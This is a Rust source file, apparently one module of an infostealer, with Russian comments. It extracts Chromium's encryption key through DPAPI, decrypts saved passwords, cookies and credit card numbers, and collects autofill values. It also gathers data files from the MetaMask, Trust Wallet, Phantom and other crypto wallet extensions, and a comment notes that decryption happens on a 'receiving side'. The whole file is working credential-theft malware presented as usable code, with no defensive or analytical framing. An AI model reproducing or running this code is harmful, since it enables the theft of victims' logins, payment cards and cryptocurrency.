// rust | src/browser.rs | runtime: Win/macOS | цель: парсинг Login Data, Cookies, Web Data, LevelDB
use std::fs;
use std::path::{Path, PathBuf};
use base64::{engine::general_purpose::STANDARD as B64, Engine};
use rusqlite::{Connection, OpenFlags};
use serde_json::{json, Value};

// ID крипто-расширений
pub const WALLET_IDS: &[&str] = &[
    "nkbihfbeogaeaoehlefnkodbefgpgknn", // MetaMask
    "egjidjbpglichdcondbcbdnbeeppgdph", // Trust Wallet
    "bfnaelmomeimhlpmgjnjophhpkkoljpa", // Phantom
    "fcoeoabgfenejglgabodjmbnoeaemnf",  // Ronin
    "fhjfmfjnmckjgelkplmffjkgjgkpggpm", // Binance Chain
];

/// Извлекает AES-ключ из Local State браузера (Windows: через DPAPI).
pub fn get_aes_key(local_state_path: &Path) -> Option<Vec<u8>> {
    let content = fs::read_to_string(local_state_path).ok()?;
    let json: Value = serde_json::from_str(&content).ok()?;
    let encrypted_key_b64 = json["os_crypt"]["encrypted_key"].as_str()?;

    let encrypted_key = B64.decode(encrypted_key_b64).ok()?;
    // Убираем префикс "DPAPI" (5 байт)
    let dpapi_blob = &encrypted_key[5..];

    #[cfg(windows)]
    {
        crate::dpapi::unprotect(dpapi_blob)
    }
    #[cfg(not(windows))]
    {
        Some(dpapi_blob.to_vec())
    }
}

/// Дешифрует AES-GCM значение (пароли/куки браузеров, версия Chrome 80+).
/// Формат: [31 байт префикс][12 байт nonce][ciphertext+tag]
pub fn decrypt_aes_gcm(encrypted: &[u8], key: &[u8]) -> Option<String> {
    use aes_gcm::{aead::Aead, Aes256Gcm, KeyInit, Nonce};
    if encrypted.len() < 15 {
        return None;
    }
    // Пропускаем префикс "v10"/"v11" (3 байта) + 12 байт nonce
    let nonce_bytes = &encrypted[3..15];
    let ciphertext = &encrypted[15..];

    let cipher = Aes256Gcm::new_from_slice(key).ok()?;
    let nonce = Nonce::from_slice(nonce_bytes);
    let plain = cipher.decrypt(nonce, ciphertext).ok()?;
    String::from_utf8(plain).ok()
}

/// Парсит Login Data (SQLite) — возвращает список логинов.
pub fn parse_logins(login_data: &Path, aes_key: &[u8]) -> Vec<Value> {
    let mut out = Vec::new();
    let conn = match Connection::open_with_flags(
        login_data,
        OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_URI,
    ) {
        Ok(c) => c,
        Err(_) => return out,
    };

    let mut stmt = match conn.prepare(
        "SELECT origin_url, username_value, password_value, date_created FROM logins",
    ) {
        Ok(s) => s,
        Err(_) => return out,
    };

    let rows = stmt.query_map([], |row| {
        let url: String = row.get(0)?;
        let user: String = row.get(1)?;
        let enc: Vec<u8> = row.get(2)?;
        let created: i64 = row.get(3).unwrap_or(0);
        Ok((url, user, enc, created))
    });

    if let Ok(rows) = rows {
        for r in rows.flatten() {
            let (url, user, enc, created) = r;
            let pass = decrypt_aes_gcm(&enc, aes_key).unwrap_or_default();
            if !user.is_empty() || !pass.is_empty() {
                out.push(json!({
                    "site": url,
                    "user": user,
                    "pass": pass,
                    "created": created
                }));
            }
        }
    }
    out
}

/// Парсит Cookies (SQLite).
pub fn parse_cookies(cookies_db: &Path, aes_key: &[u8]) -> Vec<Value> {
    let mut out = Vec::new();
    let conn = match Connection::open_with_flags(
        cookies_db,
        OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_URI,
    ) {
        Ok(c) => c,
        Err(_) => return out,
    };

    let mut stmt = match conn.prepare(
        "SELECT host_key, name, encrypted_value FROM cookies",
    ) {
        Ok(s) => s,
        Err(_) => return out,
    };

    let rows = stmt.query_map([], |row| {
        let host: String = row.get(0)?;
        let name: String = row.get(1)?;
        let enc: Vec<u8> = row.get(2)?;
        Ok((host, name, enc))
    });

    if let Ok(rows) = rows {
        for r in rows.flatten() {
            let (host, name, enc) = r;
            let val = decrypt_aes_gcm(&enc, aes_key).unwrap_or_default();
            if !val.is_empty() {
                out.push(json!({"host": host, "name": name, "value": val}));
            }
        }
    }
    out
}

/// Парсит Web Data (кредитки, автозаполнение).
pub fn parse_web_data(web_data: &Path, aes_key: &[u8]) -> Vec<Value> {
    let mut out = Vec::new();
    let conn = match Connection::open_with_flags(
        web_data,
        OpenFlags::SQLITE_OPEN_READ_ONLY | OpenFlags::SQLITE_OPEN_URI,
    ) {
        Ok(c) => c,
        Err(_) => return out,
    };

    if let Ok(mut stmt) = conn.prepare(
        "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards",
    ) {
        if let Ok(rows) = stmt.query_map([], |row| {
            let name: String = row.get(0).unwrap_or_default();
            let mon: String = row.get(1).unwrap_or_default();
            let yr: String = row.get(2).unwrap_or_default();
            let enc: Vec<u8> = row.get(3)?;
            Ok((name, mon, yr, enc))
        }) {
            for r in rows.flatten() {
                let (name, mon, yr, enc) = r;
                let card = decrypt_aes_gcm(&enc, aes_key).unwrap_or_default();
                if !card.is_empty() {
                    out.push(json!({"type":"card","name":name,"exp":format!("{}/{}",mon,yr),"number":card}));
                }
            }
        }
    }

    if let Ok(mut stmt) = conn.prepare(
        "SELECT name, value FROM autofill",
    ) {
        if let Ok(rows) = stmt.query_map([], |row| {
            let name: String = row.get(0)?;
            let val: String = row.get(1)?;
            Ok((name, val))
        }) {
            for r in rows.flatten() {
                let (name, val) = r;
                if !val.is_empty() {
                    out.push(json!({"type":"autofill","field":name,"value":val}));
                }
            }
        }
    }
    out
}

/// Собирает LevelDB крипто-расширений (сырые .ldb/.log — расшифровка на приёмной стороне).
pub fn harvest_wallets(ext_settings: &Path, profile_tag: &str) -> Vec<Value> {
    let mut out = Vec::new();
    if !ext_settings.exists() {
        return out;
    }
    for wid in WALLET_IDS.iter() {
        let wp = ext_settings.join(wid);
        if wp.exists() {
            if let Ok(rd) = fs::read_dir(&wp) {
                for e in rd.flatten() {
                    let p = e.path();
                    if p.is_file() {
                        if let Ok(data) = fs::read(&p) {
                            out.push(json!({
                                "wallet": wid,
                                "profile": profile_tag,
                                "file": p.file_name().unwrap_or_default().to_string_lossy(),
                                "size": data.len(),
                                "hex_head": hex::encode(&data[..data.len().min(64)])
                            }));
                        }
                    }
                }
            }
        }
    }
    out
}

/// Главный сборщик данных браузера.
pub fn harvest_browser(browser_root: &Path, tag: &str) -> Option<Value> {
    let local_state = browser_root.join("Local State");
    if !local_state.exists() {
        return None;
    }
    let aes_key = get_aes_key(&local_state)?;

    let mut logins = Vec::new();
    let mut cookies = Vec::new();
    let mut web_data = Vec::new();
    let mut wallets = Vec::new();

    if let Ok(rd) = fs::read_dir(browser_root) {
        for e in rd.flatten() {
            let prof = e.path();
            if !prof.is_dir() { continue; }
            let pname = match prof.file_name().and_then(|n| n.to_str()) {
                Some("Default") => "Default",
                Some(s) if s.starts_with("Profile") => s,
                _ => continue,
            };
            let full_tag = format!("{}:{}", tag, pname);

            let ld = prof.join("Login Data");
            if ld.exists() {
                logins.extend(parse_logins(&ld, &aes_key));
            }
            let ck = prof.join("Cookies");
            if ck.exists() {
                cookies.extend(parse_cookies(&ck, &aes_key));
            }
            let wd = prof.join("Web Data");
            if wd.exists() {
                web_data.extend(parse_web_data(&wd, &aes_key));
            }
            let les = prof.join("Local Extension Settings");
            if les.exists() {
                wallets.extend(harvest_wallets(&les, &full_tag));
            }
        }
    }

    if logins.is_empty() && cookies.is_empty() && wallets.is_empty() {
        return None;
    }

    Some(json!({
        "browser": tag,
        "logins": logins,
        "cookies": cookies,
        "web_data": web_data,
        "wallets": wallets
    }))
}